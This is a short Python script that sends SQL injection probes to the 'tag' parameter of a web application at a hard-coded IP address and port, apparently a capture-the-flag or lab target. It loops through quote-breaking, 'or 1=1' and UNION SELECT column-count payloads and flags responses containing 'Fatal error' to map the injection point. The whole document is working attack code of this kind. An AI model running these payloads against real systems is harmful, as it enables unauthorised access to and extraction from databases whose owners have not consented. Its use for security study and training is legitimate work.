# -*- coding: utf-8 -*-
import json, requests, urllib3, re, sys
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def g(path):
    r = S.get(BASE + path, timeout=25)
    return r


def tag(t, verbose=False):
    from urllib.parse import quote
    path = "/?tag=" + quote(t, safe="")
    r = g(path)
    t2 = r.text
    # extract post titles
    titles = re.findall(r'class="post-title"[^>]*>(.*?)<', t2, re.S)
    return r.status_code, len(t2), titles, t2


if __name__ == "__main__":
    for t in ["php", "php'", "php' -- -", "php' or '1'='1", "php' union select 1-- -",
              "php' union select 1,2-- -", "php' union select 1,2,3-- -",
              "php' union select 1,2,3,4-- -"]:
        st, ln, ti, body = tag(t)
        err = "Fatal error" in body
        print("TAG %-32r [%s] len=%s titles=%s err=%s" % (t, st, ln, ti[:6], err))
        if err:
            print("   ", " ".join(body.split())[:300])
